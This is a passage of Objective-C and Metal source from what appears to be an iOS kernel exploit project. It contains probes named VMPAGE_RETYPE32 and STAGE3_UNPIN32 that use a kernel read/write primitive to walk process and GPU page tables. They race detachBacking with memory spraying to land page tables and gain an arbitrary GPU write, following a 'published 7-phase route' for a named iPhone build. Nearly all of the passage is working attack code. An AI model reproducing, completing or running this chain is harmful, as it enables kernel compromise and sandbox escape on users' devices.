                            flipped = 1; flippedAt = (uint64_t)r;
                            PLog(@"FLIP r=%d lvl=%lld held=%luMB q0=%016llx q1=%016llx NOWPA=%#llx",
                                 r, (long long)lvl, (unsigned long)(r+1)*16, probe8[0], probe8[1], nowPA);
                            // window is open NOW: spray is already running, take dense samples
                            for (int s2 = 0; s2 < 40; ++s2) {
                                CLS30("win-old", vPA);
                                if (nowPA) CLS30("win-new", nowPA);
                                usleep(3000);
                            }
                        }
                    }
                    if (r % 4 == 3) { CLS30("ramp", vPA); }
                    if (lvl < 26) { PLog(@"RAMP REACHED r=%d lvl=%lld held=%luMB sprayRounds=%ld",
                                         r, (long long)lvl, (unsigned long)(r+1)*16, g_sprayRounds); break; }
                }
            }
            PLog(@"RAMP done flipped=%d remapped=%d held=%luMB lvl=%lld sprayRounds=%ld touched=%ld",
                 flipped, remapped, (unsigned long)hold.count*16, (long long)lvl,
                 g_sprayRounds, g_sprayTouched);

            // post-flip: keep spraying, sample old PA densely
            for (int t = 0; t < 60; ++t) {
                usleep(50000);
                CLS30("post", vPA);
                if (t % 10 == 0) META30("post", vPA);
            }
            PLog(@"RELEASE");
            [hold removeAllObjects];
            for (int t = 0; t < 20; ++t) {
                usleep(100000);
                CLS30("rel", vPA);
                if (t % 5 == 0) META30("rel", vPA);
            }
            g_sprayStop = 1;
            if (sprayOn) pthread_join(spray, NULL);
            PLog(@"SPRAY final rounds=%ld touched=%ld", g_sprayRounds, g_sprayTouched);
            PLog(@"VMPAGE_RETYPE30 done");
            UATWriteReport(@"vmpage_retype30.log");
            exit(0);
        }
    });
}
__attribute__((constructor(135)))
static void VmpageRetype30Ctor(void){ VmpageRetype30Entry(); }

// ============================================================================
// VMPAGE_RETYPE32: PT_LANDED detector v8 — plain Shared buffer + detachBacking.
//
//   RETYPE31 blocked because newBufferWithBytesNoCopy placed its GPU page
//   tables at +10.2GiB, above the +9GiB alias guard. Plain MTLResourceStorage
//   ModeShared buffers historically land in the low region, and Session 29 §13
//   already proved -[IOGPUMetalBuffer detachBacking] works on ordinary buffers.
//   So: identical race design as RETYPE31, but victims are plain Shared
//   buffers. Anchoring retries across device rebuilds until every table page
//   sits inside the guard.
//
//   Run with env VMPAGE_RETYPE32=1.
// ============================================================================
static volatile int g_spray32Stop = 0;
static volatile long g_spray32Rounds = 0;

static void *SprayThread32(void *arg)
{
    (void)arg;
    const size_t REGION = (size_t)1 << 30;
    const size_t STEP   = (size_t)2 << 20;
    while (!g_spray32Stop) {
        void *p = mmap(NULL, REGION, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p == MAP_FAILED) { usleep(1000); continue; }
        volatile char *b = (volatile char *)p;
        for (size_t off = 0; off < REGION; off += STEP) b[off] = (char)(off >> 20);
        munmap(p, REGION);
        g_spray32Rounds++;
    }
    return NULL;
}

static void VmpageRetype32Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--vmpage-retype32") == 0) hit = YES;
    if (!hit && getenv("VMPAGE_RETYPE32") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"VMPAGE_RETYPE32 begin pid=%d", getpid());
            UATWriteReport(@"vmpage_retype32.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;

            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            uint64_t vmLo = (uint64_t)firstPnum << 14;
            uint64_t vmHi = (uint64_t)(firstPnum + count) << 14;
            PLog(@"ROOT delta=%#llx vm_pages=[%#llx,%#llx)", delta, vmLo, vmHi);

            uint64_t guard = 0x10240000000ULL;
            const char *genv = getenv("ALIAS_MAX_PA");
            if (genv) { uint64_t g=0; if (sscanf(genv,"%llx",(unsigned long long*)&g)==1 && g) guard=g; }

            const uint64_t tm = 0x0000ffffffffc000ULL;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            uint64_t canary32 = 0xCAFE32323232BEEFULL;
            SEL dbs = NSSelectorFromString(@"detachBacking");

            // ---- anchor: plain Shared buffers, rebuild device until in-guard ----
            enum { NV = 4 };
            id<MTLDevice> dev = nil; id<MTLCommandQueue> q = nil;
            id<MTLBuffer> vics[NV]; memset(vics, 0, sizeof vics);
            uint64_t vpa[NV]; memset(vpa, 0, sizeof vpa);
            int anchored = 0;
            for (int attempt = 0; attempt < 24 && !anchored; ++attempt) {
                dev = MTLCreateSystemDefaultDevice();
                q = [dev newCommandQueue];
                NSError *err = nil;
                id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
                id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
                for (int i = 0; i < NV; ++i) vics[i] = nil;
                for (int i = 0; i < NV; ++i) {
                    vics[i] = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
                    if (!vics[i]) break;
                    for (int j = 0; j < 2048; ++j)
                        ((uint64_t *)vics[i].contents)[j] = canary32 + (uint64_t)i;
                }
                if (!vics[NV-1]) { PLog(@"ATT%d alloc fail", attempt); dev=nil; q=nil; continue; }
                if (pso) {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    for (int i = 0; i < NV; ++i) {
                        id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                        [en setComputePipelineState:pso];
                        [en setBuffer:vics[i] offset:0 atIndex:0];
                        [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                        [en endEncoding];
                    }
                    [cb commit]; [cb waitUntilCompleted];
                }
                // ctx slot
                uint64_t TTBAT = 0;
                RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
                uint64_t w[128]; memset(w, 0, sizeof w);
                for (int i = 0; i < 128; ++i) RawRead(TTBAT + (uint64_t)i * 8, &w[i], 8);
                int slot = -1;
                for (int c = 0; c < 64; ++c) if (w[c*2] & 1) slot = c;
                if (slot < 0) { PLog(@"ATT%d no ctx", attempt); dev=nil; q=nil; continue; }
                uint64_t gpuRootPA = w[slot*2] & 0x3FFFFFFC000ULL;
                if (gpuRootPA >= guard) { PLog(@"ATT%d root=%#llx above guard", attempt, gpuRootPA); dev=nil; q=nil; continue; }
                uint64_t groot[2048]; memset(groot,0,sizeof groot);
                if (!RawRead(gpuRootPA + delta, groot, 0x4000)) { PLog(@"ATT%d root read fail", attempt); dev=nil; q=nil; continue; }
                // walk all victims; all must anchor or we rebuild
                int okAll = 1;
                for (int i = 0; i < NV && okAll; ++i) {
                    uint64_t gva = (uint64_t)vics[i].gpuAddress;
                    uint64_t l0=(gva>>36)&0x7ff, l1=(gva>>25)&0x7ff, l2=(gva>>14)&0x7ff;
                    uint64_t e0 = groot[l0], p1 = e0 & tm;
                    if ((e0&3)!=3 || p1 >= guard) { PLog(@"ATT%d V%d e0=%016llx p1=%#llx bad", attempt, i, e0, p1); okAll=0; break; }
                    uint64_t t1[2048]; memset(t1,0,sizeof t1);
                    if (!RawRead(p1 + delta, t1, 0x4000)) { PLog(@"ATT%d V%d l1 read fail", attempt, i); okAll=0; break; }
                    uint64_t e1 = t1[l1], p2 = e1 & tm;
                    if ((e1&3)!=3 || p2 >= guard) { PLog(@"ATT%d V%d e1=%016llx p2=%#llx bad", attempt, i, e1, p2); okAll=0; break; }
                    uint64_t t2[2048]; memset(t2,0,sizeof t2);
                    if (!RawRead(p2 + delta, t2, 0x4000)) { PLog(@"ATT%d V%d l2 read fail", attempt, i); okAll=0; break; }
                    uint64_t e2 = t2[l2], leaf = e2 & tm;
                    if ((e2&3)!=3 || leaf >= guard || leaf < vmLo || leaf >= vmHi) {
                        PLog(@"ATT%d V%d e2=%016llx leaf=%#llx bad", attempt, i, e2, leaf); okAll=0; break; }
                    vpa[i] = leaf;
                }
                if (!okAll) { for (int i=0;i<NV;++i) vpa[i]=0; dev=nil; q=nil; continue; }
                anchored = 1;
                PLog(@"ATT%d ANCHORED slot=%d root=%#llx", attempt, slot, gpuRootPA);
                for (int i = 0; i < NV; ++i)
                    PLog(@"  V%d gva=%#llx pa=%#llx", i, (uint64_t)vics[i].gpuAddress, vpa[i]);
            }
            if (!anchored) { PLog(@"no anchored victim set"); exit(7); }
            PLog(@"detachBacking responds=%d", (int)[vics[0] respondsToSelector:dbs]);
            if (![vics[0] respondsToSelector:dbs]) { PLog(@"detach unavailable"); exit(8); }

            int64_t lvl = 0; size_t lsz = sizeof lvl;
            sysctlbyname("kern.memorystatus_level", &lvl, &lsz, NULL, 0);
            PLog(@"LVL start=%lld", (long long)lvl);

            #define CLS32(tag, pa) do { \
                if ((pa) && (pa) < guard) { \
                    uint64_t b8[8]; memset(b8, 0, sizeof b8); \
                    BOOL ok = RawRead((pa) + delta, b8, 64); \
                    int pte = 0, nz = 0; \
                    for (int i2 = 0; i2 < 8; ++i2) { \
                        uint64_t v2 = b8[i2]; \
                        if (v2) nz++; \
                        uint64_t pa2 = v2 & tm; \
                        if ((v2 & 3) == 3 && pa2 >= vmLo && pa2 < vmHi && (pa2 & 0xfff) == 0) pte++; \
                    } \
                    const char *c2 = "OTHER"; \
                    if (!ok) c2 = "READFAIL"; \
                    else if ((b8[0] & 0xFFFFFFFFFFFF0000ULL) == (canary32 & 0xFFFFFFFFFFFF0000ULL) && !pte) c2 = "MAGIC"; \
                    else if (nz == 0) c2 = "ZERO"; \
                    else if (pte >= 2) c2 = "PT"; \
                    PLog(@"CLS %-10s pa=%#llx cls=%-8s ok=%d pte=%d nz=%d q0=%016llx", \
                         tag, (uint64_t)(pa), c2, ok, pte, nz, b8[0]); \
                    if (c2[0]=='P' && c2[1]=='T') PLog(@"*** PT_LANDED pa=%#llx tag=%s ***", (uint64_t)(pa), tag); \
                } \
            } while (0)

            #define META32(tag, pa) do { \
                uint64_t pn = (pa) >> 14; \
                if ((pa) && pn >= firstPnum && pn < (uint64_t)firstPnum + count) { \
                    uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL; \
                    uint64_t r8[8]; memset(r8, 0, sizeof r8); \
                    BOOL ok = RawRead(meta, r8, 64); \
                    PLog(@"META %-10s pa=%#llx qs=%u wire=%u fl=%#x ok=%d", \
                         tag, (uint64_t)(pa), (unsigned)((r8[5]>>16)&0xf), \
                         (unsigned)(r8[5]&0xffff), (unsigned)((r8[5]>>24)&0xff), ok); \
                } \
            } while (0)

            for (int i = 0; i < NV; ++i) { META32("pre", vpa[i]); CLS32("pre", vpa[i]); }

            pthread_t spray; int sprayOn = 0;
            if (getenv("SPRAY_OFF") == NULL) {
                if (pthread_create(&spray, NULL, SprayThread32, NULL) == 0) sprayOn = 1;
            }
            PLog(@"SPRAY started=%d", sprayOn);

            int rounds = 30;
            for (int rd = 0; rd < rounds; ++rd) {
                for (int i = 0; i < NV; ++i)
                    if (vics[i] && [vics[i] respondsToSelector:dbs]) [vics[i] performSelector:dbs];
                // dense sampling of the OLD PAs for ~120ms after detach
                for (int s2 = 0; s2 < 40; ++s2) {
                    for (int i = 0; i < NV; ++i) if (vpa[i]) CLS32("win", vpa[i]);
                    usleep(3000);
                }
                if (rd + 1 < rounds) {
                    // fresh plain Shared victims, re-anchor against the same device
                    for (int i = 0; i < NV; ++i) {
                        vics[i] = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
                        vpa[i] = 0;
                        if (!vics[i]) continue;
                        for (int j = 0; j < 2048; ++j)
                            ((uint64_t *)vics[i].contents)[j] = canary32 + (uint64_t)i;
                    }
                    NSError *err2 = nil;
                    id<MTLLibrary> lib2 = [dev newLibraryWithSource:src options:nil error:&err2];
                    id<MTLComputePipelineState> pso2 = lib2 ? [dev newComputePipelineStateWithFunction:[lib2 newFunctionWithName:@"k"] error:&err2] : nil;
                    if (pso2) {
                        id<MTLCommandBuffer> cb = [q commandBuffer];
                        for (int i = 0; i < NV; ++i) {
                            if (!vics[i]) continue;
                            id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                            [en setComputePipelineState:pso2];
                            [en setBuffer:vics[i] offset:0 atIndex:0];
                            [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                            [en endEncoding];
                        }
                        [cb commit]; [cb waitUntilCompleted];
                    }
                }
            }
            PLog(@"RACE done rounds=%d sprayRounds=%ld", rounds, g_spray32Rounds);
            g_spray32Stop = 1;
            if (sprayOn) pthread_join(spray, NULL);
            PLog(@"SPRAY final rounds=%ld", g_spray32Rounds);
            PLog(@"VMPAGE_RETYPE32 done");
            UATWriteReport(@"vmpage_retype32.log");
            exit(0);
        }
    });
}
__attribute__((constructor(137)))
static void VmpageRetype32Ctor(void){ VmpageRetype32Entry(); }

// ============================================================================
// STAGE3_UNPIN32: Phase 3 of the 7-phase route — actively drop the SPTM ref.
//
//   The published 7-phase route (Blu3Jay74, iPhone19,3 / 24A437 — the same OS
//   build as ours) is:
//     1 kernel r/w  2 vm_pages ledger + page layout  3 GPU page UNPIN
//     (sptm refcount decrease)  4 forged page accepted by allocator
//     5 sptm retype -> usable l3 page table  6 sandbox survival  7 write
//
//   Ours already has 1 and 2. This probe attacks 3 properly.
//
//   What we learned from RETYPE29 run7: qs starts at 14 (wired) and falls to
//   11 about 400ms after the first GPU frame — that is a NATURAL unwire, not
//   something we caused. So "wait for qs!=14" is worthless. Phase 3 needs an
//   ACTIVE drop that we can distinguish from the natural one.
//
//   Design: two arms, run back to back with identical allocation order.
//     ARM A (control)  : no detach, just sample qs at fixed ticks
//     ARM B (treatment): detachBacking at the moment qs is observed == 14
//   The signature we want in ARM B but not ARM A: qs leaves 14 (or wire drops)
//   WITHIN the ~ms following the detach, i.e. causally, not on the natural
//   400ms schedule. We log a timestamped qs series for both arms so the two
//   can be compared offline.
//
//   Also records the raw vm_page qword5 and the flag byte so the exact bit
//   that changes is captured (qs = bits 23:16, wire = bits 15:0, fl = 31:24).
//
//   Run with env STAGE3_UNPIN32=1.
// ============================================================================
static int g_lastQ = -1;
static int g_lastW = -1;
static uint64_t g_lastRaw5 = 0;

// Re-walk the GPU page tables for one gpuAddress via the physmap alias.
// Returns the leaf PA (0 on failure); *outOk=1 on a valid leaf.
static uint64_t GpuWalkLeaf(uint64_t rootPA, uint64_t gva, uint64_t delta,
                            uint64_t guard, uint64_t tm, int *outOk)
{
    *outOk = 0;
    if (rootPA == 0 || rootPA >= guard) return 0;
    uint64_t t0[2048]; memset(t0, 0, sizeof t0);
    if (!RawRead(rootPA + delta, t0, 0x4000)) return 0;
    uint64_t l0 = (gva >> 36) & 0x7ff, l1 = (gva >> 25) & 0x7ff, l2 = (gva >> 14) & 0x7ff;
    uint64_t e0 = t0[l0], p1 = e0 & tm;
    if ((e0 & 3) != 3 || p1 >= guard) return 0;
    uint64_t t1[2048]; memset(t1, 0, sizeof t1);
    if (!RawRead(p1 + delta, t1, 0x4000)) return 0;
    uint64_t e1 = t1[l1], p2 = e1 & tm;
    if ((e1 & 3) != 3 || p2 >= guard) return 0;
    uint64_t t2[2048]; memset(t2, 0, sizeof t2);
    if (!RawRead(p2 + delta, t2, 0x4000)) return 0;
    uint64_t e2 = t2[l2], leaf = e2 & tm;
    if ((e2 & 3) != 3) return 0;
    *outOk = 1;
    return leaf;
}

static volatile int g_f15run = 0;
static volatile long g_f15cnt[8];
static volatile uint64_t g_f15last[8];
static void *F15FaultThread(void *arg)
{
    int tid = (int)(intptr_t)arg;
    const size_t span = (size_t)4 << 30;     // 16GB VA per round
    const size_t stride = (size_t)0x2000000;  // 32MB -> fresh L3 table
    while (g_f15run) {
        void *p = mmap(NULL, span, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
        if (p == MAP_FAILED) { usleep(1000); continue; }
        g_f15last[tid] = (uint64_t)p;
        volatile char *b = (volatile char *)p;
        for (size_t off = 0; off < span && g_f15run; off += stride) {
            b[off] = (char)(0x41 + tid);
            g_f15cnt[tid]++;
        }
        usleep(30000);  // keep the freshly allocated L3 tables alive briefly
        if (!g_f15run) break;   // keep last mapping so its page tables stay
        munmap(p, span);
    }
    return NULL;
}


// ---- v110: continuous MTL4 raw-address GPU writer thread -------------------
static volatile int g_v110run = 0;
static uint64_t g_v111gva = 0;
static void *g_v111cpu = NULL;
static NSUInteger g_victim_sz = 16384;
static volatile long g_v110cnt = 0;
static id<MTLDevice> g_v110dev;
static id<MTL4CommandQueue> g_v110q;
static id<MTL4CommandAllocator> g_v110alloc;
static id<MTL4ArgumentTable> g_v110at;
static id<MTLComputePipelineState> g_v110pso;
static void *V110WriterThread(void *arg)
{
    (void)arg;
    @autoreleasepool {
        while (g_v110run) {
            @autoreleasepool {
                id<MTL4CommandBuffer> cb4 = [g_v110dev newCommandBuffer];
                if (!cb4) break;
                [cb4 beginCommandBufferWithAllocator:g_v110alloc];
                id<MTL4ComputeCommandEncoder> en4 = [cb4 computeCommandEncoder];
                [en4 setComputePipelineState:g_v110pso];
                [en4 setArgumentTable:g_v110at];
                [en4 dispatchThreads:MTLSizeMake(4096,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en4 endEncoding];
                [cb4 endCommandBuffer];
                [g_v110q commit:&cb4 count:1 options:nil];
                g_v110cnt++;
                usleep(200);
            }
        }
    }
    return NULL;
}


// ---- v113: argument-buffer pointer-slot GPU writer ------------------------
// The encoded .pointer slot in an argument buffer is a raw GPU VA; a compute
// kernel storing through it writes to ANY GPU VA via the normal GMMU path
// (no MTL4 setAddress arena restriction, no Metal retain of the target).
static volatile int g_v113run = 0;
static volatile long g_v113cnt = 0;
static id<MTLDevice> g_v113dev;
static id<MTLCommandQueue> g_v113q;
static id<MTLComputePipelineState> g_v113pso;
static id<MTLBuffer> g_v113arg;
static int g_v113off = 0;
static uint64_t g_v113gva = 0;
static pthread_t g_v113th;
static void *V113WriterThread(void *arg)
{
    (void)arg;
    @autoreleasepool {
        while (g_v113run) {
            @autoreleasepool {
                if (!g_v113arg || !g_v113pso || !g_v113q) break;
                id<MTLCommandBuffer> cb = [g_v113q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:g_v113pso];
                [en setBuffer:g_v113arg offset:0 atIndex:0];
                [en useResource:g_v113arg usage:MTLResourceUsageRead];
                [en dispatchThreads:MTLSizeMake(2048,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding];
                [cb commit];
                g_v113cnt++;
                usleep(100);
            }
        }
    }
    return NULL;
}

static void Stage3Unpin32Entry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--stage3-unpin32") == 0) hit = YES;
    if (!hit && getenv("STAGE3_UNPIN32") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            dispatch_async(dispatch_get_main_queue(), ^{
                [[UIApplication sharedApplication] setIdleTimerDisabled:YES];
                // keep running ~30 s after the device locks
                [UIApplication.sharedApplication beginBackgroundTaskWithName:@"probe" expirationHandler:^{}];
                StartSilentAudioKeepAlive();
            });
            PLog(@"STAGE3_UNPIN32 begin pid=%d", getpid());
            UATWriteReport(@"stage3_unpin32.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) { PLog(@"krw_init FAIL (%d)", st); exit(1); }
            uint64_t slide = krw_info().kernelSlide;
            krw_kread_bulk_session_begin();
            KRWProcessLayout layout = {0};
            if (!krw_process_layout(&layout)) { PLog(@"layout fail"); exit(2); }
            uint64_t head = 0;
            if (!KReadRawPtr(layout.allproc + slide, &head)) { PLog(@"allproc fail"); exit(3); }
            int32_t selfPid = getpid();
            uint64_t proc = head, selfProc = 0;
            for (int i = 0; proc && i < 4096; ++i) {
                int32_t pid = -1;
                if (!RawRead(proc + layout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                uint64_t nxt = 0; if (!RawRead(proc, &nxt, 8)) break;
                proc = Canon47(nxt);
            }
            if (!selfProc) { PLog(@"self proc not found"); exit(4); }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            RawRead(selfProc + layout.procROOffset, &procRO, 8); procRO = Canon47(procRO);
            RawRead(procRO + 0x8, &task, 8); task = Canon47(task);
            RawRead(task + 0x28, &map, 8); map = Canon47(map);
            RawRead(map + 0x58, &pmap, 8); pmap = Canon47(pmap);
            uint64_t rootVA = 0, rootPA = 0;
            RawRead(pmap, &rootVA, 8);
            RawRead(pmap + 8, &rootPA, 8);
            uint64_t delta = rootVA - rootPA;

            uint32_t firstPnum = 0; uint64_t pagesEnd = 0, pagesPtr = 0;
            RawRead(0xfffffe0007e80000ULL + slide, &firstPnum, 4);
            RawRead(0xfffffe0007e80008ULL + slide, &pagesEnd, 8);
            RawRead(0xfffffe0007e80010ULL + slide, &pagesPtr, 8);
            uint32_t count = (uint32_t)((pagesEnd - pagesPtr) / 0x40);
            uint64_t vmLo = (uint64_t)firstPnum << 14;
            uint64_t vmHi = (uint64_t)(firstPnum + count) << 14;
            PLog(@"ROOT delta=%#llx vm_pages=[%#llx,%#llx)", delta, vmLo, vmHi);

            uint64_t guard = 0x10240000000ULL;
            const char *genv = getenv("ALIAS_MAX_PA");
            if (genv) { uint64_t g=0; if (sscanf(genv,"%llx",(unsigned long long*)&g)==1 && g) guard=g; }

            const uint64_t tm = 0x0000ffffffffc000ULL;
            NSString *src = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
            SEL dbs = NSSelectorFromString(@"detachBacking");

            // ---- helper: read vm_page metadata for a PA, return qs/wire/fl ----
            // vm_page stride 0x40, qword index 5 holds wire(u16)|qs(u8)|fl(u8)|busy
            #define META32(tag, pa) do { \
                uint64_t pn = (pa) >> 14; \
                g_lastQ = -1; g_lastW = -1; g_lastRaw5 = 0; \
                if ((pa) && pn >= firstPnum && pn < (uint64_t)firstPnum + count) { \
                    uint64_t meta = pagesPtr + (pn - firstPnum) * 0x40ULL; \
                    uint64_t r8[8]; memset(r8, 0, sizeof r8); \
                    BOOL ok = RawRead(meta, r8, 64); \
                    unsigned qs = (unsigned)((r8[5]>>16)&0xf); \
                    unsigned wr = (unsigned)(r8[5]&0xffff); \
                    unsigned fl = (unsigned)((r8[5]>>24)&0xff); \
                    unsigned qsHi = (unsigned)((r8[5]>>20)&0xf); \
                    g_lastQ = (int)qs; g_lastW = (int)wr; g_lastRaw5 = r8[5]; \
                    PLog(@"META %-9s t=%llu pa=%#llx qs=%u qsHi=%u wire=%u fl=%#x ok=%d raw5=%016llx", \
                         tag, (unsigned long long)(mach_absolute_time()/1000000ULL), \
                         (uint64_t)(pa), qs, qsHi, wr, fl, ok, r8[5]); \
                } else { PLog(@"META %-9s pa=%#llx OUTSIDE vm_pages", tag, (uint64_t)(pa)); } \
            } while (0)

            // ---- anchor a victim: plain Shared, GPU touched, in-guard tables ----
            {
                const uint64_t apVa[4] = {0xfffffe0007e817a0ULL, 0xfffffe0007e80e18ULL, 0xfffffe0007ec0c70ULL, 0xfffffe0007e80e10ULL};
                for (int k = 0; k < 4; ++k) {
                    uint64_t v = 0; BOOL ok = RawRead(apVa[k] + slide, &v, 8);
                    PLog(@"APERT[%d] va=%#llx ok=%d val=%#llx minusDelta=%#llx", k, apVa[k] + slide, ok, v, v - delta);
                }
            }
            id<MTLDevice> dev = nil; id<MTLCommandQueue> q = nil;
            id<MTLBuffer> vics[4]; memset(vics, 0, sizeof vics);
            uint64_t vpa[4]; memset(vpa, 0, sizeof vpa);
            uint64_t vE2[4]; memset(vE2, 0, sizeof vE2);
            uint64_t vE0[4]; memset(vE0, 0, sizeof vE0);
            uint64_t vP2[4]; memset(vP2, 0, sizeof vP2);
            uint32_t vL2[4]; memset(vL2, 0, sizeof vL2);
            uint64_t vcan = 0xCAFE32323232BEEFULL;
            int anchored = 0;
            uint64_t anchoredRoot = 0;
            int anchoredSlot = -1;
            int rootAbove = 0;
            void *rampHold[24]; memset(rampHold, 0, sizeof rampHold);
            size_t rampTotal = 0;
            // Pre-ramp: the GPU root page is allocated once per process (first
            // MTLCreateSystemDefaultDevice caches the device, later attempts
            // reuse the same slot/root). The root must already be below the
            // physmap aperture guard on attempt 0.
            int preChunks = 12;
            { const char *penv = getenv("PRE_RAMP_MB"); if (penv) { int mb = atoi(penv); if (mb >= 0 && mb <= 2560) preChunks = mb / 128; } }
            for (int k = 0; k < preChunks && k < 24; ++k) {
                size_t chunk = 128ULL << 20;
                void *m = mmap(NULL, chunk, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
                if (m != MAP_FAILED) { memset(m, 0x5a, chunk); rampHold[k] = m; rampTotal += chunk; }
            }
            PLog(@"pre-ramp held=%zuMB", rampTotal >> 20);
            for (int attempt = 0; attempt < 24 && !anchored; ++attempt) {
                // RAMP: hold physical pages so the kernel free list is pushed
                // below the physmap aperture guard (GPU root pages were landing
                // at +10.65 GiB, just above the 0x10240000000 guard).
                if (attempt > 0 && attempt < 24 && (attempt % 4) == 0) {
                    size_t chunk = 128ULL << 20;
                    void *m = mmap(NULL, chunk, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
                    if (m != MAP_FAILED) { memset(m, 0x5a, chunk); rampHold[attempt] = m; rampTotal += chunk; }
                    PLog(@"ATT%d ramp held=%zuMB", attempt, rampTotal >> 20);
                }
                // snapshot TTBAT BEFORE creating our device, so the ctx slot we
                // own is identified by the before/after diff (not "highest valid",
                // which grabs the system slot 7).
                uint64_t TTBAT = 0;
                RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
                uint64_t before[128]; memset(before, 0, sizeof before);
                for (int c = 4; c < 16; ++c) RawRead(TTBAT + (uint64_t)c * 16, &before[c*2], 16);

                dev = MTLCreateSystemDefaultDevice();
                q = [dev newCommandQueue];
                NSError *err = nil;
                id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
                id<MTLComputePipelineState> pso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err] : nil;
                for (int i = 0; i < 4; ++i) vics[i] = nil;
                NSUInteger vsz = 16384;
                { const char *senv = getenv("F86VICTIM_SZ"); if (senv) { int sv = atoi(senv); if (sv >= 4096 && sv <= 16384) vsz = (NSUInteger)sv; } }
                g_victim_sz = vsz;
                for (int i = 0; i < 4; ++i) {
                    vics[i] = [dev newBufferWithLength:vsz options:MTLResourceStorageModeShared];
                    if (!vics[i]) break;
                    for (NSUInteger j = 0; j < vsz/8; ++j) ((uint64_t *)vics[i].contents)[j] = vcan + (uint64_t)i;
                }
                PLog(@"ATT%d victim size=%lu", attempt, (unsigned long)vsz);
                if (!dev) { PLog(@"ATT%d MTLCreateSystemDefaultDevice returned nil", attempt); continue; }
                if (!vics[3]) { PLog(@"ATT%d vics alloc fail (dev=%p q=%p)", attempt, dev, q); dev=nil; q=nil; continue; }
                if (pso) {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    for (int i = 0; i < 4; ++i) {
                        id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                        [en setComputePipelineState:pso];
                        [en setBuffer:vics[i] offset:0 atIndex:0];
                        [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
